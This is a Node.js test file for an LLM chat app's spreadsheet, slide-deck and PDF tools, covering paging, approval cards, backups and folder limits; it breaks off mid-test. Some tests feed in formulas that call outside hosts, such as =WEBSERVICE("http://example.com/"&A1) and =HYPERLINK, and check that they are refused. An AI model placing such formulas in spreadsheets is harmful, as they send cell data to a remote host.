"use strict";
// read_xlsx, read_pptx, write_xlsx and write_pptx (officetools.js and officewrite.js) as the tools
// the model calls: paths and kinds, the shape of a reply and its paging, the approval card's look
// ahead, backups and the stale-card guard. The file formats are tested in xlsx.test.js and
// pptx.test.js; here the files come from those modules, and from the workbook and presentation
// that Excel and PowerPoint wrote (test/fixtures).

const test = require("node:test");
const assert = require("node:assert/strict");
const fs = require("fs");
const os = require("os");
const path = require("path");

const ft = require("../filetools");
const wt = require("../writetools");
const xlsx = require("../xlsx");
const pptx = require("../pptx");

const T = { timeout: 30000 };

// ---------- the folders ----------

const base = fs.realpathSync.native(fs.mkdtempSync(path.join(os.tmpdir(), "llmchat-office-")));
const root = path.join(base, "root");
const readOnly = path.join(base, "readonly");
const outside = path.join(base, "outside");
const own = path.join(root, "chat-data");
const backups = path.join(base, "backups");
for (const d of [root, readOnly, outside, own]) fs.mkdirSync(d, { recursive: true });
test.after(() => fs.rmSync(base, { recursive: true, force: true }));

const fixture = (name) => path.join(__dirname, "fixtures", name);
const put = (rel, data) => {
  const full = path.join(root, rel);
  fs.mkdirSync(path.dirname(full), { recursive: true });
  fs.writeFileSync(full, data);
  return full;
};
const readOpts = (extra) => Object.assign({ roots: [root, readOnly], denyDirs: [own] }, extra);
const writeOpts = (extra) => Object.assign({ roots: [root, readOnly], writable: [root], denyDirs: [own], backupDir: backups, mode: "run" }, extra);
const rd = (name, args) => ft.runTool(name, args, readOpts());
const wr = (name, args, extra) => wt.runWriteTool(name, args, writeOpts(extra));
const fixtureCopy = (name, as) => put(as || name, fs.readFileSync(fixture(name)));
const rowNumbers = (text) => [...text.matchAll(/^(\d+): /gm)].map((m) => Number(m[1]));

// ---------- read_xlsx ----------

test("read_xlsx reads the workbook that Excel wrote", T, async () => {
  const p = fixtureCopy("office-sample.xlsx");
  const r = await rd("read_xlsx", { path: p });
  assert.equal(r.ok, true, r.text);
  assert.match(r.text, /^Workbook .*office-sample\.xlsx \(\d/);
  assert.ok(r.text.includes("Sheets: 1 \"Data\" (A1:F10); 2 \"Résumé & Co\" (B3:D5); 3 \"Hidden\" (A1, hidden)"), r.text);
  assert.ok(r.text.includes("1: Name\tQty\tPrice\tTotal\tDate\tDone"), r.text);
  assert.ok(r.text.includes("2: Apple\t3\t1.25\t3.75\t2026-01-15\tTRUE"), r.text);
  assert.ok(r.text.includes("two\\nlines"), "a newline inside a cell is shown as \\n");
  assert.match(r.text, /Merged cells: A6:C6/);
  assert.ok(r.text.includes("sparse: starts at B3"));
  assert.ok(!r.text.includes("secret"), "a hidden sheet is listed but not read unless asked for");
  assert.match(r.text, /\[All 2 sheets shown\.\]$/);
  assert.match(r.summary, /^Read office-sample\.xlsx/);
});

test("read_xlsx: a sheet by name, by number or hidden; a range; formulas", T, async () => {
  const p = fixtureCopy("office-sample.xlsx");
  let r = await rd("read_xlsx", { path: p, sheet: "hidden" });
  assert.equal(r.ok, true, r.text);
  assert.ok(r.text.includes("1: secret"), r.text);
  assert.match(r.text, /\[The whole sheet\.\]$/);
  r = await rd("read_xlsx", { path: p, sheet: 2 });
  assert.ok(r.text.includes("sparse: starts at B3") && !r.text.includes("Apple"), r.text);
  r = await rd("read_xlsx", { path: p, sheet_name: "Data", cell_range: "A2:B3" });
  assert.ok(r.text.includes("2: Apple\t3") && r.text.includes("3: Banana\t12") && !r.text.includes("Cherry"), r.text);
  assert.match(r.text, /\[The whole range\.\]$/);
  r = await rd("read_xlsx", { path: p, sheet: "Data", range: "D2:D5", show_formulas: true });
  assert.ok(/D2: =B2\*C2\s+\(3\.75\)/.test(r.text), r.text);
  assert.ok(r.text.includes("D5: =SUM(D2:D4)"), r.text);
  r = await rd("read_xlsx", { path: p, sheet: "Data", range: "Z50:Z60" });
  assert.equal(r.ok, true, r.text);
  assert.match(r.text, /nothing in that range/);
});

test("read_xlsx: a sheet that does not exist, and a range that is not one, say what to do", T, async () => {
  const p = fixtureCopy("office-sample.xlsx");
  let r = await rd("read_xlsx", { path: p, sheet: "Nope" });
  assert.equal(r.ok, false);
  assert.ok(r.text.includes("Data") && r.text.includes("Hidden"), "it lists the real names: " + r.text);
  r = await rd("read_xlsx", { path: p, range: "A1-B2:??" });
  assert.equal(r.ok, false);
  assert.match(r.text, /A1:D20|range/i);
});

test("read_xlsx pages a long sheet, and the pages together are the whole sheet", T, async () => {
  const rows = ["id,text"];
  for (let i = 1; i <= 1500; i++) rows.push(i + ",row number " + i);
  const p = put("big.xlsx", xlsx.buildXlsx("## Big\n" + rows.join("\n")));
  const seen = [];
  let args = { path: p, sheet: "Big" };
  let pages = 0;
  for (; pages < 20; pages++) {
    const r = await rd("read_xlsx", args);
    assert.equal(r.ok, true, r.text);
    const nums = rowNumbers(r.text);
    assert.ok(nums.length >= 1 && nums.length <= 500, "rows in a reply: " + nums.length);
    seen.push(...nums);
    const more = /call read_xlsx with sheet="Big" and range="([A-Z]+\d+:[A-Z]+\d+)"/.exec(r.text);
    if (!more) {
      assert.match(r.text, /\[The whole (sheet|range)\.\]$/);
      break;
    }
    args = { path: p, sheet: "Big", range: more[1] };
  }
  assert.ok(pages >= 3, "1,501 rows take at least 4 replies, took " + (pages + 1));
  assert.deepEqual(seen, Array.from({ length: 1501 }, (_, i) => i + 1), "every row once, in order");
});

test("read_xlsx cuts a very long cell, and a reply stays within the read limits", T, async () => {
  const p = put("long.xlsx", xlsx.buildXlsx("## S\nname,text\nx," + "w".repeat(5000)));
  const r = await rd("read_xlsx", { path: p });
  assert.equal(r.ok, true, r.text);
  assert.match(r.text, /\.\.\. \[line cut\]/);
  assert.ok(r.text.length < ft.LIMITS.readChars + 3000, String(r.text.length));
});

test("read_xlsx and read_pptx refuse what is not theirs, in words that say what to use", T, async () => {
  const x = fixtureCopy("office-sample.xlsx");
  const pp = fixtureCopy("office-sample.pptx");
  let r = await rd("read_xlsx", { path: pp });
  assert.equal(r.ok, false);
  assert.match(r.text, /Use read_pptx/);
  r = await rd("read_pptx", { path: x });
  assert.match(r.text, /Use read_xlsx/);
  r = await rd("read_file", { path: x });
  assert.match(r.text, /Use read_xlsx/);
  r = await rd("read_file", { path: pp });
  assert.match(r.text, /Use read_pptx/);
  r = await rd("read_xlsx", { path: put("old.xls", "x") });
  assert.match(r.text, /older Office file/);
  assert.match(r.text, /Save As/);
  r = await rd("read_pptx", { path: put("old.ppt", "x") });
  assert.match(r.text, /older Office file/);
  r = await rd("read_xlsx", { path: put("notes.txt", "hello") });
  assert.match(r.text, /reads \.xlsx files only/);
  r = await rd("read_xlsx", { path: path.dirname(x) });
  assert.match(r.text, /is a folder/);
  r = await rd("read_xlsx", { path: path.join(root, "missing.xlsx") });
  assert.equal(r.ok, false);
  r = await rd("read_xlsx", { path: path.join(outside, "a.xlsx") });
  assert.equal(r.ok, false);
  assert.match(r.text, /outside|allowed/i);
  r = await rd("read_xlsx", {});
  assert.equal(r.ok, false);
});

test("a file named .xlsx that is not a workbook, or is an older or protected one, is explained", T, async () => {
  let r = await rd("read_xlsx", { path: put("fake.xlsx", "this is only text, not a ZIP archive at all") });
  assert.equal(r.ok, false);
  assert.match(r.text, /damaged|not a/i);
  const ole = Buffer.concat([Buffer.from([0xd0, 0xcf, 0x11, 0xe0, 0xa1, 0xb1, 0x1a, 0xe1]), Buffer.alloc(600)]);
  r = await rd("read_xlsx", { path: put("ole.xlsx", ole) });
  assert.equal(r.ok, false);
  assert.match(r.text, /\.xls|password/i);
  r = await rd("read_pptx", { path: put("ole.pptx", ole) });
  assert.match(r.text, /\.ppt|password/i);
  r = await rd("read_pptx", { path: fixtureCopy("office-sample.xlsx", "wrong.pptx") });
  assert.equal(r.ok, false);
  assert.match(r.text, /Excel|workbook|\.xlsx/);
});

test("the approval card for a read: sheet, range and slide; a call that cannot work is answered at once", T, async () => {
  const x = fixtureCopy("office-sample.xlsx");
  const pp = fixtureCopy("office-sample.pptx");
  let c = await ft.checkTool("read_xlsx", { path: x, sheet: "Data", range: "A1:B2", show_formulas: true }, readOpts());
  assert.equal(c.ok, true, c.text);
  assert.equal(c.card.tool, "read_xlsx");
  assert.equal(c.card.path, x);
  assert.equal(c.card.sheet, "Data");
  assert.equal(c.card.range, "A1:B2");
  assert.equal(c.card.formulas, true);
  c = await ft.checkTool("read_pptx", { path: pp, slide: 2 }, readOpts());
  assert.equal(c.card.slide, 2);
  c = await ft.checkTool("read_pptx", { path: pp, start_line: 3, end_line: 9 }, readOpts());
  assert.equal(c.card.start, 3);
  assert.equal(c.card.end, 9);
  for (const [name, p, re] of [
    ["read_xlsx", path.dirname(x), /is a folder/],
    ["read_xlsx", pp, /Use read_pptx/],
    ["read_pptx", put("t.txt", "x"), /reads \.pptx files only/],
    ["read_xlsx", undefined, /path is needed/],
  ]) {
    c = await ft.checkTool(name, p === undefined ? {} : { path: p }, readOpts());
    assert.equal(c.ok, false, name);
    assert.match(c.text, re);
    assert.equal(c.card, undefined);
  }
});

// ---------- read_pptx ----------

test("read_pptx reads the presentation that PowerPoint wrote, or one slide of it", T, async () => {
  const p = fixtureCopy("office-sample.pptx");
  let r = await rd("read_pptx", { path: p });
  assert.equal(r.ok, true, r.text);
  assert.match(r.text, /^Presentation .*office-sample\.pptx \(\d.*4 slides/);
  assert.match(r.text, /\d+: ## Slide 1: Cancer as an Infectious Disease/);
  assert.ok(r.text.includes("Team 7 — research proposal"));
  assert.ok(/\d+: ## Slide 2: Aims/.test(r.text) && r.text.includes("- First aim") && r.text.includes("  - Sub point"), r.text);
  assert.ok(r.text.includes("Notes: Speaker notes for slide two."), r.text);
  assert.ok(r.text.includes("Gene\tFold change") && r.text.includes("radD\t2.4"), r.text);
  assert.match(r.text, /## Slide 4 \(hidden\)/);
  assert.match(r.text, /\[The whole presentation, \d+ lines\.\]$/);
  r = await rd("read_pptx", { path: p, slide: 2 });
  assert.equal(r.ok, true, r.text);
  assert.ok(r.text.includes("## Slide 2: Aims") && !r.text.includes("Cancer as an"), r.text);
  assert.match(r.summary, /slide 2/);
  r = await rd("read_pptx", { path: p, slide: 9 });
  assert.equal(r.ok, false);
  assert.match(r.text, /4 slides/);
  r = await rd("read_pptx", { path: p, start_line: 99 });
  assert.match(r.text, /past the end/);
  r = await rd("read_pptx", { path: p, start_line: 5, end_line: 2 });
  assert.match(r.text, /before start_line/);
});

test("read_pptx slide=N is slide N even when an earlier slide could not be read, and says why a slide is missing", T, async () => {
  const zip = require("../zip");
  const deck = pptx.buildPptx("## One\n- ONE\n\n## Two\n- TWO\n\n## Three\n- THREE\n\n## Four\n- FOUR");
  const z = zip.readZip(deck);
  assert.ok(z.has("ppt/slides/slide2.xml"));
  const damaged = zip.writeZip(z.names.filter((n) => n !== "ppt/slides/slide2.xml").map((n) => ({ name: n, data: z.get(n) })));
  const p = put("gap.pptx", damaged);
  let r = await rd("read_pptx", { path: p, slide: 3 });
  assert.equal(r.ok, true, r.text);
  assert.match(r.text, /## Slide 3: Three/);
  assert.doesNotMatch(r.text, /FOUR/, "slide 3 is slide 3, not the slide after the one that is missing");
  r = await rd("read_pptx", { path: p, slide: 4 });
  assert.equal(r.ok, true, r.text);
  assert.match(r.text, /## Slide 4: Four/);
  r = await rd("read_pptx", { path: p, slide: 2 });
  assert.equal(r.ok, false);
  assert.match(r.text, /Slide 2 could not be read/);
  assert.doesNotMatch(r.text, /no slide 2/);
  r = await rd("read_pptx", { path: p, slide: 5 });
  assert.match(r.text, /4 slides; there is no slide 5/);
  r = await rd("read_pptx", { path: p, slide: 0 });
  assert.match(r.text, /there is no slide 0/);

  // A deck that was cut at the size limit: the slides after the cut exist, and the reply says why they are not there.
  const real = pptx.readPptx;
  try {
    pptx.readPptx = () => ({ text: "## Slide 1: A\nx\n\n## Slide 2: B\ny", slideCount: 40, tables: 0, notes: [],
      slides: [{ index: 1, firstLine: 1, lastLine: 2 }, { index: 2, firstLine: 4, lastLine: 5 }],
      truncated: { message: "The text of this presentation is longer than the 400,000 characters this tool shows: slides 3 to 40 are not shown." } });
    r = await rd("read_pptx", { path: p, slide: 40 });
    assert.equal(r.ok, false);
    assert.match(r.text, /Slide 40 was not read/);
    assert.match(r.text, /400,000 characters/);
    assert.doesNotMatch(r.text, /there is no slide/);
    r = await rd("read_pptx", { path: p, slide: 2 });
    assert.equal(r.ok, true, r.text);
  } finally { pptx.readPptx = real; }
});

test("read_pptx marks a line it had to cut, as read_file and read_xlsx do", T, async () => {
  const long = Array.from({ length: 400 }, (_, i) => "word" + i).join(" ") + " END-OF-LINE";
  assert.ok(long.length > ft.LIMITS.lineChars);
  // The writer will not make a slide with a line this long, so the reader is given one (PowerPoint can).
  const p = put("longline.pptx", pptx.buildPptx("## One\n- short"));
  const real = pptx.readPptx;
  try {
    pptx.readPptx = () => ({ text: "## Slide 1: One\n" + long + "\n- short", slideCount: 1, tables: 0, notes: [],
      slides: [{ index: 1, firstLine: 1, lastLine: 3 }], truncated: null });
    const r = await rd("read_pptx", { path: p });
    assert.equal(r.ok, true, r.text);
    assert.match(r.text, /\n2: word0 word1 .* \.\.\. \[line cut\]\n3: - short\n/);
    assert.ok(!r.text.includes("END-OF-LINE"));
  } finally { pptx.readPptx = real; }
  const short = await rd("read_pptx", { path: fixtureCopy("office-sample.pptx", "sample-short.pptx") });
  assert.doesNotMatch(short.text, /line cut/);
});

test("read_pptx pages a long deck, and the pages together are the whole text", T, async () => {
  const deck = [];
  for (let i = 1; i <= 150; i++) deck.push("## Slide " + i + ": Topic " + i + "\n- first point of " + i + "\n- second point of " + i + "\n- third point of " + i);
  const p = put("long.pptx", pptx.buildPptx(deck.join("\n\n")));
  const lines = [];
  let total = 0;
  let args = { path: p };
  for (let pages = 0; pages < 20; pages++) {
    const r = await rd("read_pptx", args);
    assert.equal(r.ok, true, r.text);
    const nums = rowNumbers(r.text);
    assert.ok(nums.length >= 1 && nums.length <= 500, String(nums.length));
    total = Number(/of ([\d,]+)\./.exec(r.text)[1].replace(/,/g, ""));
    lines.push(...nums);
    const more = /call read_pptx with start_line=(\d+)/.exec(r.text);
    if (!more) break;
    assert.equal(Number(more[1]), nums[nums.length - 1] + 1);
    args = { path: p, start_line: Number(more[1]) };
  }
  assert.ok(lines.length >= 600, "at least the 600 lines of text: " + lines.length);
  assert.deepEqual(lines, Array.from({ length: lines.length }, (_, i) => i + 1), "every line once, in order");
  assert.ok(total === lines.length, "the reply says how many lines there are: " + total + " vs " + lines.length);
});

// ---------- write_xlsx ----------

test("write_xlsx creates a workbook that read_xlsx reads back", T, async () => {
  const p = path.join(root, "made", "deeper", "t.xlsx");
  const r = await wr("write_xlsx", { path: p, content: "## Data\nName,Qty,Date\nApple,3,2026-01-15\n\"007\",=B2*2,\n## Notes\nonly one cell\n" });
  assert.equal(r.ok, true, r.text);
  assert.match(r.text, /^Created .*t\.xlsx \(/);
  assert.match(r.text, /2 sheets: "Data" \(3 rows, 3 columns\), "Notes" \(1 row, 1 column\)/);
  assert.match(r.text, /read_xlsx/);
  const back = await rd("read_xlsx", { path: p, sheet: "Data" });
  assert.equal(back.ok, true, back.text);
  assert.ok(back.text.includes("1: Name\tQty\tDate"), back.text);
  assert.ok(back.text.includes("2: Apple\t3\t2026-01-15"), back.text);
  assert.ok(back.text.includes("3: 007\t=B2*2"), "text stays text, a formula without a saved result shows as =...: " + back.text);
  assert.ok(fs.statSync(p).size > 1000);
});

test("write_xlsx: check mode shows the card and writes nothing; a run follows the card", T, async () => {
  const p = path.join(root, "card.xlsx");
  const c = await wr("write_xlsx", { path: p, content: "a,b\n1,2" }, { mode: "check" });
  assert.equal(c.ok, true, c.text);
  assert.equal(fs.existsSync(p), false);
  assert.equal(c.card.tool, "write_xlsx");
  assert.equal(c.card.action, "Create");
  assert.equal(c.card.path, p);
  assert.equal(c.card.exists, false);
  assert.match(c.card.detail, /1 sheet: "Sheet1" \(2 rows, 2 columns\)/);
  assert.equal(c.card.preview, "a,b\n1,2");
  assert.ok(c.card.newSize > 500);
  assert.deepEqual(c.expect, { exists: false, path: p });
  const r = await wr("write_xlsx", { path: p, content: "a,b\n1,2" }, { expect: c.expect });
  assert.equal(r.ok, true, r.text);
  assert.ok(fs.existsSync(p));
});

test("write_xlsx does not replace a workbook unless asked, warns, and backs it up", T, async () => {
  const p = put("keep.xlsx", fs.readFileSync(fixture("office-sample.xlsx")));
  const old = fs.readFileSync(p);
  let r = await wr("write_xlsx", { path: p, content: "x,y\n1,2" });
  assert.equal(r.ok, false);
  assert.match(r.text, /already exists/);
  assert.match(r.text, /overwrite: true/);
  assert.deepEqual(fs.readFileSync(p), old, "untouched");
  const c = await wr("write_xlsx", { path: p, content: "x,y\n1,2", overwrite: true }, { mode: "check" });
  assert.equal(c.card.action, "Replace");
  assert.equal(c.card.exists, true);
  assert.equal(c.card.oldSize, old.length);
  assert.match(c.card.warnings[0], /replaced by a new one made from the text/);
  r = await wr("write_xlsx", { path: p, content: "x,y\n1,2", overwrite: true }, { expect: c.expect });
  assert.equal(r.ok, true, r.text);
  assert.match(r.text, /^Replaced /);
  const saved = /The previous version was saved as (.+)\./.exec(r.text);
  assert.ok(saved, r.text);
  assert.deepEqual(fs.readFileSync(saved[1]), old, "the backup is the old workbook");
  assert.notDeepEqual(fs.readFileSync(p), old);
});

test("write_xlsx refuses a card that went stale, the wrong names and the wrong places", T, async () => {
  const p = put("stale.xlsx", xlsx.buildXlsx("a\n1"));
  const c = await wr("write_xlsx", { path: p, content: "b\n2", overwrite: true }, { mode: "check" });
  fs.writeFileSync(p, xlsx.buildXlsx("a\n1\n2\n3"));
  const before = fs.readFileSync(p);
  let r = await wr("write_xlsx", { path: p, content: "b\n2", overwrite: true }, { expect: c.expect });
  assert.equal(r.ok, false);
  assert.match(r.text, /changed after the user was asked/);
  assert.deepEqual(fs.readFileSync(p), before);
  r = await wr("write_xlsx", { path: path.join(root, "t.txt"), content: "a" });
  assert.match(r.text, /does not end in \.xlsx/);
  r = await wr("write_xlsx", { path: path.join(root, "t.xlsx.exe"), content: "a" });
  assert.equal(r.ok, false);
  r = await wr("write_xlsx", { path: path.join(root, "t.pptx"), content: "a" });
  assert.match(r.text, /does not end in \.xlsx/);
  r = await wr("write_xlsx", { path: path.join(readOnly, "t.xlsx"), content: "a" });
  assert.equal(r.ok, false);
  assert.match(r.text, /read-only for the model/);
  assert.equal(fs.existsSync(path.join(readOnly, "t.xlsx")), false);
  r = await wr("write_xlsx", { path: path.join(outside, "t.xlsx"), content: "a" });
  assert.equal(r.ok, false);
  r = await wr("write_file", { path: path.join(root, "w.xlsx"), content: "a" });
  assert.equal(r.ok, false);
  assert.match(r.text, /Use write_xlsx/);
  r = await wr("write_file", { path: path.join(root, "w.pptx"), content: "a" });
  assert.match(r.text, /Use write_pptx/);
  r = await wr("edit_file", { path: p, old_text: "a", new_text: "b" });
  assert.equal(r.ok, false, "edit_file still does not edit binary files");
});

test("write_xlsx passes on the module's refusals, and takes rows sent as a list", T, async () => {
  let r = await wr("write_xlsx", { path: path.join(root, "bad1.xlsx"), content: "## A\n1\n## a\n2" });
  assert.equal(r.ok, false);
  assert.match(r.text, /Two sheets are called "a"/);
  r = await wr("write_xlsx", { path: path.join(root, "bad2.xlsx"), content: "x\n=WEBSERVICE(\"http://example.com/\"&A1)" });
  assert.equal(r.ok, false);
  assert.match(r.text, /by hand/);
  assert.equal(fs.existsSync(path.join(root, "bad2.xlsx")), false);
  r = await wr("write_xlsx", { path: path.join(root, "bad3.xlsx"), content: "" });
  assert.equal(r.ok, false);
  r = await wr("write_xlsx", { path: path.join(root, "bad4.xlsx") });
  assert.match(r.text, /content is required/);
  const p = path.join(root, "rows.xlsx");
  r = await wr("write_xlsx", { path: p, content: [["Name", "Qty"], ["Apple", 3], ["Pear", 5]] });
  assert.equal(r.ok, true, r.text);
  const back = await rd("read_xlsx", { path: p });
  assert.ok(back.text.includes("2: Apple\t3") && back.text.includes("3: Pear\t5"), back.text);
  r = await wr("write_xlsx", { path: path.join(root, "rows2.xlsx"), content: { sheets: [{ name: "One", rows: [["a", true]] }] } });
  assert.equal(r.ok, true, r.text);
  r = await wr("write_xlsx", { path: path.join(root, "rows3.xlsx"), content: { sheets: "nope" } });
  assert.equal(r.ok, false);
  r = await wr("write_xlsx", { path: path.join(root, "rows4.xlsx"), content: 42 });
  assert.equal(r.ok, true, "a number is text, as for write_file");
  r = await wr("write_xlsx", { path: path.join(root, "rows5.xlsx"), csv: "a,b\n1,2" });
  assert.equal(r.ok, true, "another name for the content works: " + r.text);
});

test("write_xlsx: the description says how to write a formula, and a formula Excel cannot open is refused with the reason (F065, F074)", T, async () => {
  // a quoted "=SUM(A1,B1)" is plain text by design, which the model must be told; and a function
  // cannot be passed by name (the writer does not spell it _xleta.NAME)
  const def = wt.WRITE_TOOL_DEFS.find((d) => d.function.name === "write_xlsx").function.description;
  assert.match(def, /without quotes even when it holds commas, =SUM\(A1,B1\)/);
  assert.match(def, /a quoted "=\.\.\." is plain text/);
  assert.match(def, /cannot be passed by name: write =MAP\(A1:A3,LAMBDA\(x,ABS\(x\)\)\), not =MAP\(A1:A3,ABS\)/);
  const cases = [
    ["x\n=IF(A1>1,'big','small')", /single quotes that is not followed by !/],
    ["x\n=BYROW(A2:A2,_xleta.WEBSERVICE)", /by hand/],
    ["x\n=SUM(" + Array.from({ length: 256 }, () => "1").join(",") + ")", /more than 255 arguments/],
    ["x\n=IF(A1>1 AND A1<5,1,0)", /a space stands between two values/],
  ];
  for (const [i, [content, re]] of cases.entries()) {
    const p = path.join(root, "formula-bad" + i + ".xlsx");
    const r = await wr("write_xlsx", { path: p, content });
    assert.equal(r.ok, false, content);
    assert.match(r.text, re);
    assert.equal(fs.existsSync(p), false, "nothing is written for a refused formula");
  }
  // the formula as the description shows it is written, and read back as a formula
  const p = path.join(root, "formula-good.xlsx");
  const r = await wr("write_xlsx", { path: p, content: "a,b,total\n1,2,=SUM(A2,B2)\n3,4,=MAP(A3:B3,LAMBDA(x,ABS(x)))" });
  assert.equal(r.ok, true, r.text);
  const back = await rd("read_xlsx", { path: p, formulas: true });
  assert.ok(back.text.includes("=SUM(A2,B2)") && back.text.includes("=MAP(A3:B3,LAMBDA(x,ABS(x)))"), back.text);
});

test("write_xlsx takes a list of sheets ({ name, rows }) under sheets, content or { sheets }", T, async () => {
  const sheets = [{ name: "A", rows: [["h"], [1]] }, { name: "B", rows: [["q"]] }];
  for (const [label, args] of [["sheets", { sheets }], ["content as a list", { content: sheets }], ["content.sheets", { content: { sheets } }]]) {
    const p = path.join(root, "sheets-" + label.replace(/\W+/g, "-") + ".xlsx");
    const r = await wr("write_xlsx", Object.assign({ path: p }, args));
    assert.equal(r.ok, true, label + ": " + r.text);
    assert.match(r.text, /2 sheets: "A" \(2 rows, 1 column\), "B" \(1 row, 1 column\)/, label);
  }
  // rows are still rows, and a list of something that is neither is still refused
  let r = await wr("write_xlsx", { path: path.join(root, "sheets-rows.xlsx"), rows: [["h"], [1]] });
  assert.match(r.text, /1 sheet: "Sheet1" \(2 rows, 1 column\)/);
  r = await wr("write_xlsx", { path: path.join(root, "sheets-bad.xlsx"), content: [{ name: "A" }] });
  assert.equal(r.ok, false);
});

// ---------- write_pptx ----------

test("write_pptx creates a presentation that read_pptx reads back", T, async () => {
  const p = path.join(root, "decks", "d.pptx");
  const text = "## Slide 1: Cancer and microbes\nA short subtitle\n\n## Aims\n- First aim\n  - a detail\n- Second aim\nNotes: say this slowly\n\n## Results\nGene\tFold change\nradD\t2.4\narlR\t-1.1";
  const r = await wr("write_pptx", { path: p, content: text });
  assert.equal(r.ok, true, r.text);
  assert.match(r.text, /^Created .*d\.pptx \(.*; 3 slides, 1 table\)\./);
  const back = await rd("read_pptx", { path: p });
  assert.equal(back.ok, true, back.text);
  for (const s of ["## Slide 1: Cancer and microbes", "A short subtitle", "## Slide 2: Aims", "- First aim", "  - a detail", "Notes: say this slowly", "## Slide 3: Results", "radD\t2.4"]) {
    assert.ok(back.text.includes(s), s + "\n" + back.text);
  }
});

test("write_pptx: the card, replacement and the refusal of too much text", T, async () => {
  const p = path.join(root, "card.pptx");
  const c = await wr("write_pptx", { path: p, content: "## One\n- a\n- b" }, { mode: "check" });
  assert.equal(c.ok, true, c.text);
  assert.equal(c.card.detail, "1 slide");
  assert.equal(fs.existsSync(p), false);
  let r = await wr("write_pptx", { path: p, content: "## One\n- a\n- b" }, { expect: c.expect });
  assert.equal(r.ok, true, r.text);
  r = await wr("write_pptx", { path: p, content: "## Two" });
  assert.match(r.text, /already exists/);
  const old = fs.readFileSync(p);
  r = await wr("write_pptx", { path: p, content: "## Two" , overwrite: true });
  assert.equal(r.ok, true, r.text);
  const saved = /The previous version was saved as (.+)\./.exec(r.text);
  assert.deepEqual(fs.readFileSync(saved[1]), old);
  const many = "## Too much\n" + Array.from({ length: 90 }, (_, i) => "- point number " + i + " with some words in it").join("\n");
  r = await wr("write_pptx", { path: path.join(root, "toomuch.pptx"), content: many });
  assert.equal(r.ok, false);
  assert.match(r.text, /Split it|split/);
  assert.equal(fs.existsSync(path.join(root, "toomuch.pptx")), false);
  r = await wr("write_pptx", { path: path.join(root, "x.xlsx"), content: "## a" });
  assert.match(r.text, /does not end in \.pptx/);
});

test("write_pptx says when bullets nested deeper than 5 levels were moved up, in the card and in the reply", T, async () => {
  const p = path.join(root, "deep.pptx");
  const text = "## Deep\n- l1\n  - l2\n    - l3\n      - l4\n        - l5\n          - l6\n            - l7";
  const c = await wr("write_pptx", { path: p, content: text }, { mode: "check" });
  assert.equal(c.ok, true, c.text);
  assert.match((c.card.warnings || []).join(" "), /deeper than 5 levels were moved up to level 5/);
  const r = await wr("write_pptx", { path: p, content: text }, { expect: c.expect });
  assert.equal(r.ok, true, r.text);
  assert.match(r.text, /\nNote: Slide 1: bullets nested deeper than 5 levels were moved up to level 5\./);
  const plain = await wr("write_pptx", { path: path.join(root, "shallow.pptx"), content: "## S\n- a\n  - b" });
  assert.doesNotMatch(plain.text, /Note:/);
  const shallow = await wr("write_pptx", { path: path.join(root, "shallow2.pptx"), content: "## S\n- a" }, { mode: "check" });
  assert.equal(shallow.card.warnings, undefined);
});

test("a refused write leaves nothing behind", T, async () => {
  const before = fs.readdirSync(root).sort();
  const p = path.join(root, "clean.xlsx");
  const r = await wr("write_xlsx", { path: p, content: "## S\nname\n=HYPERLINK(\"http://x\")" });
  assert.equal(r.ok, false, "HYPERLINK is refused");
  assert.deepEqual(fs.readdirSync(root).sort(), before, "nothing left behind (no temporary file, no folder)");
});

// ---------- a name with a line break (macOS names may have one) ----------

test("read_xlsx, read_pptx and read_pdf on macOS: a name with a line break stays on one line of the answer", { skip: process.platform === "win32" ? "Windows cannot hold such a name" : false, timeout: 30000 }, async () => {
  const LF = String.fromCharCode(10);
  const x = fixtureCopy("office-sample.xlsx", "w" + LF + "b.xlsx");
  const pp = fixtureCopy("office-sample.pptx", "s" + LF + "d.pptx");
  const docx = put("t" + LF + "t.docx", "x");
  const folder = path.dirname(put("f" + LF + "dir/inside.txt", "x"));
  const opts = readOpts({ platform: "darwin" });
  const shown = (s) => s.replace(LF, String.fromCharCode(0xfffd));
  const clean = (r, name) => assert.ok(!r.text.includes(name), "the raw name is not in the text: " + JSON.stringify(r.text));
  let r = await ft.runTool("read_xlsx", { path: x }, opts);
  assert.equal(r.ok, true, r.text);
  assert.ok(r.text.includes(shown("w" + LF + "b.xlsx")), r.text);
  clean(r, "w" + LF + "b");
  r = await ft.runTool("read_pptx", { path: pp }, opts);
  assert.equal(r.ok, true, r.text);
  assert.ok(r.text.includes(shown("s" + LF + "d.pptx")), r.text);
  clean(r, "s" + LF + "d");
  for (const tool of ["read_xlsx", "read_pptx", "read_pdf"]) {
    r = await ft.runTool(tool, { path: docx }, opts);
    assert.equal(r.ok, false);
    assert.ok(r.text.includes(shown("t" + LF + "t.docx")), r.text);
    clean(r, "t" + LF + "t");
    r = await ft.runTool(tool, { path: folder }, opts);
    assert.equal(r.ok, false);
    assert.match(r.text, /is a folder/);
    clean(r, "f" + LF + "dir");
    const c = await ft.checkTool(tool, { path: folder }, opts);
    assert.equal(c.ok, false);
    clean(c, "f" + LF + "dir");
  }
  // elsewhere the name is what it was
  r = await ft.runTool("read_xlsx", { path: x }, readOpts({ platform: "linux" }));
  assert.equal(r.ok, true, r.text);
  assert.ok(r.text.includes("w" + LF + "b.xlsx"), "linux: the name as it is");
});

// ---------- read_pdf (pdf.js does the reading; see pdf.test.js) ----------

const PDFM = require("./helpers/pdfmake");
const pdfPage = (...lines) => "BT /F1 12 Tf 72 700 Td " + lines.map((l, i) => (i ? "0 -14 Td " : "") + "(" + l + ") Tj").join(" ") + " ET";
const putPdf = (rel, pages, o) => put(rel, PDFM.build(PDFM.simple(pages, o), "/Root 1 0 R /Info 20 0 R", o)) && path.join(root, rel);
const withInfo = (pages) => { const objs = PDFM.simple(pages); objs[20] = "(x)"; return objs; };

test("read_pdf reads a PDF: its size, pages and title, numbered lines, and says it read the whole document", T, async () => {
  const objs = PDFM.simple([pdfPage("Alpha one", "Alpha two"), pdfPage("Beta one")]);
  objs[20] = "<< /Title (A Paper) >>";
  const p = put("paper.pdf", PDFM.build(objs, "/Root 1 0 R /Info 20 0 R"));
  const r = await rd("read_pdf", { path: p });
  assert.equal(r.ok, true, r.text);
  assert.match(r.text, /^PDF .*paper\.pdf \(\d[^,]*, 2 pages, "A Paper"\)\n/);
  assert.ok(r.text.includes("1: ## Page 1\n2: Alpha one\n3: Alpha two\n4: ## Page 2\n5: Beta one"), r.text);
  assert.match(r.text, /\[The whole document, 5 lines\.\]$/);
  assert.equal(r.summary, "Read paper.pdf (whole document)");
});

test("read_pdf pages: one page, a range, a list, and the other names a model uses", T, async () => {
